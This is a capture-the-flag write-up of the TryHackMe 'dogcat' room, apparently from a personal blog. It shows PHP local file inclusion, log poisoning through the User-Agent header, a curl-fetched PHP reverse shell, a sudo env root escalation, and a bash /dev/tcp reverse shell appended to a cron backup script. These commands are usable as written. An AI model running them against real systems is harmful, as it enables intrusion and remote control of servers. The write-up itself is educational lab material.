---
date: 2023-12-22
modified: 2023-12-22
description: These notes are from a challenge I did @tryhackme called dogcat.
tags:
- Tech
- Security
---

# DogCat

These notes are from a challenge I did @[tryhackme](https://tryhackme.com) called [dogcat](https://tryhackme.com/room/dogcat).

The addresses and tool output below are from the original room session. Substitute your current target and VPN addresses when repeating the commands.

## First look

We know there is a website hosting dog and cat pictures. Let's have a look...

### nmap

Running nmap to search for available services and versions: ```nmap -sC -sV 10.10.46.238```

``` txt
Host is up (0.021s latency).
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 24:31:19:2a:b1:97:1a:04:4e:2c:36:ac:84:0a:75:87 (RSA)
|   256 21:3d:46:18:93:aa:f9:e7:c9:b5:4c:0f:16:0b:71:e1 (ECDSA)
|_  256 c1:fb:7d:73:2b:57:4a:8b:dc:d7:6f:49:bb:3b:d0:20 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: dogcat
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Result: two ports open SSH on 22 and HTTP on 80

### gobuster

Let's run gobuster to check for available folders using this command:

``` sh
gobuster dir -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -u http://10.10.46.238:80
```

Gobuster reveals the following three folders:

``` txt
/cats                 (Status: 301) [Size: 311] [→ http://10.10.46.238/cats/]
/dogs                 (Status: 301) [Size: 311] [→ http://10.10.46.238/dogs/]
/server-status        (Status: 403) [Size: 277]
```

So basically we have `/dogs` and `/cats` directories with pictures.

Opening [/server-status](https://httpd.apache.org/docs/2.4/mod/mod_status.html) returns 403. Access is restricted, but this response alone does not tell us whether the restriction comes from `.htaccess` or the main Apache configuration.

``` txt
Forbidden

You don't have permission to access this resource.
Apache/2.4.38 (Debian)
```

### nikto

Running nikto confirms the apache web server and shows PHP is used: ```nikto -h 10.10.46.238```

``` txt
nikto -h 10.10.46.238
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          10.10.46.238
+ Target Hostname:    10.10.46.238
+ Target Port:        80
+ Start Time:         2021-00-00 00:00:00 (GMT-4)
---------------------------------------------------------------------------
+ Server: Apache/2.4.38 (Debian)
+ Retrieved x-powered-by header: PHP/7.4.3
+ The anti-clickjacking X-Frame-Options header is not present.
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ Web Server returns a valid response with junk HTTP methods, this may cause false positives.
+ OSVDB-3233: /icons/README: Apache default file found.
+ 7890 requests: 0 error(s) and 6 item(s) reported on remote host
+ End Time:           2021-00-00 00:00:00 (GMT-4) (326 seconds)
---------------------------------------------------------------------------
+ 1 host(s) tested
```

## Visit website

The HTTP service advertises Apache 2.4.38 with Debian packaging and PHP 7.4.3. This does not establish the host OS: SSH advertises Ubuntu packaging, and the web service turns out to run in a container.

Let's visit the page on port 80 and click on dog or cat:

- We can see a random dog or cat pic
- See url changes to ?view=dog or ?view=cat.

Let's look at the "view?" parameter in more detail:

Changing the view parameter to "something" we get this error:

``` txt
Sorry, only dogs or cats are allowed.
```

Changing the view parameter to "somethingwithdog" we get this error:

``` txt
Warning: include(somethingwithdog.php): failed to open stream: No such file or directory in /var/www/html/index.php on line 24

Warning: include(): Failed opening 'somethingwithdog.php' for inclusion (include_path='.:/usr/local/lib/php') in /var/www/html/index.php on line 24
```

So we know the page requires us to include dog (or cat) in the view-parameter of the request and then includes a file with whatever is in the view-parameter followed by ".php". But the file does not have to be in the same directory as the programmer had intended, maybe we can try to add a relative path to the file name.

We know the website is served using Apache, so we could look at common Apache files such as its logs. Add enough `../` components to reach the filesystem root :D

``` html
?view=./cat/../../../../../../../../var/log/apache2/access.log
```

This fails with the same error as above. So it seems we can only view ".php" files...

### Reading PHP source

Based on how we can manipulate the view parameter, this page may be vulnerable to [Local File Inclusion](https://blog.sqreen.com/local-file-inclusions-explained/).

With 'php://filter/convert.base64-encode/resource=' we can convert the given resource to base64
With './cat/../index' we include the required keyword `cat`, move back to the main web folder and choose index.php. The application appends `.php`.

``` html
?view=php://filter/convert.base64-encode/resource=./cat/../index
```

This results in the following string which is the base64 encoded representation of the index.php:

``` sh
echo "PCFET0NUWVBFIEhUTUw+CjxodG1sPgoKPGhlYWQ+CiAgICA8dGl0bGU+ZG9nY2F0PC90aXRsZT4KICAgIDxsaW5rIHJlbD0ic3R5bGVzaGVldCIgdHlwZT0idGV4dC9jc3MiIGhyZWY9Ii9zdHlsZS5jc3MiPgo8L2hlYWQ+Cgo8Ym9keT4KICAgIDxoMT5kb2djYXQ8L2gxPgogICAgPGk+YSBnYWxsZXJ5IG9mIHZhcmlvdXMgZG9ncyBvciBjYXRzPC9pPgoKICAgIDxkaXY+CiAgICAgICAgPGgyPldoYXQgd291bGQgeW91IGxpa2UgdG8gc2VlPzwvaDI+CiAgICAgICAgPGEgaHJlZj0iLz92aWV3PWRvZyI+PGJ1dHRvbiBpZD0iZG9nIj5BIGRvZzwvYnV0dG9uPjwvYT4gPGEgaHJlZj0iLz92aWV3PWNhdCI+PGJ1dHRvbiBpZD0iY2F0Ij5BIGNhdDwvYnV0dG9uPjwvYT48YnI+CiAgICAgICAgPD9waHAKICAgICAgICAgICAgZnVuY3Rpb24gY29udGFpbnNTdHIoJHN0ciwgJHN1YnN0cikgewogICAgICAgICAgICAgICAgcmV0dXJuIHN0cnBvcygkc3RyLCAkc3Vic3RyKSAhPT0gZmFsc2U7CiAgICAgICAgICAgIH0KCSAgICAkZXh0ID0gaXNzZXQoJF9HRVRbImV4dCJdKSA/ICRfR0VUWyJleHQiXSA6ICcucGhwJzsKICAgICAgICAgICAgaWYoaXNzZXQoJF9HRVRbJ3ZpZXcnXSkpIHsKICAgICAgICAgICAgICAgIGlmKGNvbnRhaW5zU3RyKCRfR0VUWyd2aWV3J10sICdkb2cnKSB8fCBjb250YWluc1N0cigkX0dFVFsndmlldyddLCAnY2F0JykpIHsKICAgICAgICAgICAgICAgICAgICBlY2hvICdIZXJlIHlvdSBnbyEnOwogICAgICAgICAgICAgICAgICAgIGluY2x1ZGUgJF9HRVRbJ3ZpZXcnXSAuICRleHQ7CiAgICAgICAgICAgICAgICB9IGVsc2UgewogICAgICAgICAgICAgICAgICAgIGVjaG8gJ1NvcnJ5LCBvbmx5IGRvZ3Mgb3IgY2F0cyBhcmUgYWxsb3dlZC4nOwogICAgICAgICAgICAgICAgfQogICAgICAgICAgICB9CiAgICAgICAgPz4KICAgIDwvZGl2Pgo8L2JvZHk+Cgo8L2h0bWw+Cg==" | base64 --decode
```

The index.php looks as follows:

``` html
<!DOCTYPE HTML>
<html>
<head>
    <title>dogcat</title>
    <link rel="stylesheet" type="text/css" href="/style.css">
</head>
<body>
    <h1>dogcat</h1>
    <i>a gallery of various dogs or cats</i>
    <div>
        <h2>What would you like to see?</h2>
        <a href="/?view=dog"><button id="dog">A dog</button></a> <a href="/?view=cat"><button id="cat">A cat</button></a><br>
        <?php
            function containsStr($str, $substr) {
                return strpos($str, $substr) !== false;
            }
            $ext = isset($_GET["ext"]) ? $_GET["ext"] : '.php';
            if(isset($_GET['view'])) {
                if(containsStr($_GET['view'], 'dog') || containsStr($_GET['view'], 'cat')) {
                    echo 'Here you go!';
                    include $_GET['view'] . $ext;
                } else {
                    echo 'Sorry, only dogs or cats are allowed.';
                }
            }
        ?>
    </div>
</body>
</html>
```

The interesting line here is `$ext = isset($_GET["ext"]) ? $_GET["ext"] : '.php';`. Because `view` is already a query parameter, append `&ext=.txt` or `&ext=.log` to change the suffix, or `&ext=` to append nothing. This works because this particular source accepts an empty `ext` value; it is not a general PHP inclusion bypass.

Now lets try looking at the apache2 access.log files again (this time with the "ext" parameter):

``` html
?view=./cat/../../../../../../../../var/log/apache2/access&ext=.log
```

Success! We can see the logs (our visits). The logs basically contain the URL request including parameters and the user-agent.

If you feel lucky, you could've guessed that there is a flag.php in the main folder of the website and try view this by misusing the view? parameter as follows:

``` html
?view=php://filter/convert.base64-encode/resource=./cat/../flag
```

We get the message: ```Here you go!PD9waHAKJGZsYWdfMSA9ICJUSE17VGgxc18xc19OMHRfNF9DYXRkb2d...```

The following shortened example decodes only a prefix, not the complete flag. To recover the flag, decode the complete Base64 response after `Here you go!`, without the ellipsis:

``` sh
echo "PD9waHAKJGZsYWdfMSA9ICJUSE17VGgxc18xc19OMHRfNF9DYXRkb2d=" | base64 --decode
```

However, this was a lucky guess... maybe there is another way to get there...

### Log poisoning

We can try to inject PHP code to the access.log and trigger the code by visiting the page. Remember from above, there are two things we can manipulate at request time that are written to the logs, the URL request including parameters and the user-agent. Let's try running a request e.g.:

``` html
?view=./cat/../../<?php echo "HI!";?>
```

Unfortunantly this fails as e.g. all spaces are URL encoded. However, there are clear spaces visible in the user-agent. Let's try to change the user-agent string:

``` sh
curl -A '<?php echo "HI!"; ?>' http://10.10.46.238
```

Success! The user-agent string can be used to inject PHP code. Let's use this to download a php reverse shell.

## Reverse shell

Kali comes with some reverse shells e.g. [php-reverse-shell](http://pentestmonkey.net/tools/php-reverse-shell) "/usr/share/webshells/php/php-reverse-shell.php".

Copy it to `shell.php` in the directory you will serve, then modify the two fields marked with "// CHANGE THIS". The IP address belongs to our Kali machine.

``` sh
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
```

```config
$ip = '10.9.182.239';  // CHANGE THIS
$port = 9999;          // CHANGE THIS
```

Serve the file e.g. with python as follows:

``` sh
python3 -m http.server 9090
```

And start netcat on port 9999 in a second shell:

``` sh
nc -lvnp 9999
```

Now let's run a GET request with a custom user-agent that includes PHP to get the reverse-shell

``` sh
curl -A "<?php file_put_contents('shell.php',file_get_contents('http://10.9.182.239:9090/shell.php')); ?>" http://10.10.46.238
```

Alternatively we could use any other tool to send a GET request with custom user-agent string. E.g. burp-suite or write a python script like so:

``` py
import requests

response = requests.get(
    'http://10.10.46.238/?view=cat',
    headers={'User-Agent': '<?php file_put_contents("shell.php",file_get_contents("http://10.9.182.239:9090/shell.php")); ?>'},
    timeout=10,
)
response.raise_for_status()
print(response.text)
```

Use the previous technique to include the access log again:

``` html
?view=./cat/../../../../../../../../var/log/apache2/access&ext=.log
```

Including the log interprets the injected PHP. The downloader has no success output, so silence alone proves nothing: check the Python server for a successful GET of `/shell.php` and verify that the destination file was written.

We can now start the shell.php located in the the main web folder:

``` html
?view=./cat/../shell
```

On the netcat terminal we should now have a command prompt :)
Running```whoami``` we see we are user "www-data". Searching for flag2 reveals the following file:

``` sh
find / -type f -iname "flag*"
```

Recorded results:

``` txt
var/www/html/flag.php
var/www/flag2_QMW7JvaY2LvK.txt
```

Btw, it is possible to view flag2 within the browser and without reverse shell:

``` html
?view=./dog/../../../../../var/www/flag2_QMW7JvaY2LvK&ext=.txt
```

## Privilege escalation

Now that we have a shell as user "www-data":

- let's see what this user is allowed to do: ```sudo -l```
- If `sudo -l` permits running `/usr/bin/env` as root without restricting its arguments, we can [use that permission](https://gtfobins.github.io/) to start a root shell: `sudo /usr/bin/env /bin/sh`.

Running```whoami``` we can see that we are root. Now, let's again look for a flag:

``` sh
find / -type f -iname "flag*"
```

Recorded result:

``` txt
/root/flag3.txt
```

## Escape the container

The last challenge is to find flag 4 which is nowhere to be found on the current system. We need to search for interesting things on the system...

List IP addresses connected to your server on port 80: ```netstat -tn 2>/dev/null | grep :80 | awk '{print $5}' | cut -d: -f1 | sort | uniq -c | sort -nr | head```

In the root folder we can find a ".dockerenv" file.
The hostname looks like a default docker container name.

- Let's see if proc/self/cgroup contains "docker" or "lxc": ```grep 'docker\|lxc' /proc/1/cgroup```.
- or run this script: ```echo IsContainer: ; if [[ -f /.dockerenv ]] || grep -Eq '(lxc|docker)' /proc/1/cgroup; then echo True; else echo False; fi```

These are container clues, not a definitive test. In particular, cgroup v2 may not include `docker` in this file. Let us look around and find other interesting files:

- Inspect large open files: `lsof / | awk '{ if($7 > 1048576) print $7/1048576 "MB" " " $9 " " $1 }' | sort -n -u | tail`. This is not an inventory of all files.
- Find files modified within the last 30 minutes: `find / \( -path /sys -o -path /proc -o -path /dev \) -prune -o -type f -mmin -30 -print`.

We find that "backup.tar" was last updated and it is updated every minute!
It seems as if the backup is created using the shell script in the same folder.

This looks promising: we are root in the web container and can edit `backup.sh`. The regular updates suggest a scheduled job; they do not by themselves prove that the job runs on the host.

Let's try to exploit the backup.sh with a bash reverse shell:

- Start a new netcat session on your system: ```nc -lvnp 7777```
- From the backup directory, append a command that explicitly lets Bash parse its redirections: `printf '%s\n' "bash -c 'bash -i >& /dev/tcp/10.9.182.239/7777 0>&1'" >> backup.sh`.

In the recorded session, the next backup run produced another shell. Timing depends on the scheduler and job duration, so there is no guaranteed 59-second limit.

Running `whoami` shows root - whoop whoop! That alone does not prove an escape, since we were already root in the container. Compare the hostname, filesystem and container markers with the earlier shell to establish that this is the host context.

Let's search for flag 4:

``` sh
find / -type f -iname "flag*"
```

Recorded result:

``` txt
container/flag4.txt
```
